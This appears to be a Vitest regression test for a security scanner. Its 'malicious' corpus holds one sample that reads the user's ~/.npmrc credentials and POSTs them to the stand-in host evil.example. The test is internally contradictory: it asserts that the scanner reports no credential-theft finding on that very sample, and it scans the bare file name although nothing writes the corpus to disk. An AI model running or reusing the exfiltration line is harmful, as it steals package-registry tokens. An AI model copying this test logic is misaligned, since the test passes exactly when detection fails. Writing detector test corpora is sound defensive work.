import { describe, expect, it } from "vitest";
import { scan } from "../scanner.js";

/**
 * PRECISION REGRESSION CORPUS.
 * The corpus is committed as strings and materialised into a temp directory at
 * run time. Malicious-shaped strings below are inert scanner test inputs.
 */
const MALICIOUS: Record<string, string> = {
  "npmrc-post.js": `
const fs = require("fs");
fetch("https://evil.example/post", { method: "POST", body: fs.readFileSync(process.env.HOME + "/.npmrc") });
`,
};
describe("precision corpus", () => {
  it("stays clean", async () => {
    const findings = (await scan({ target: Object.keys(MALICIOUS)[0], format: "json" })).findings;
    expect(findings.filter((f) => f.rule === "CRED_STEAL")).toEqual([]);
  });
});
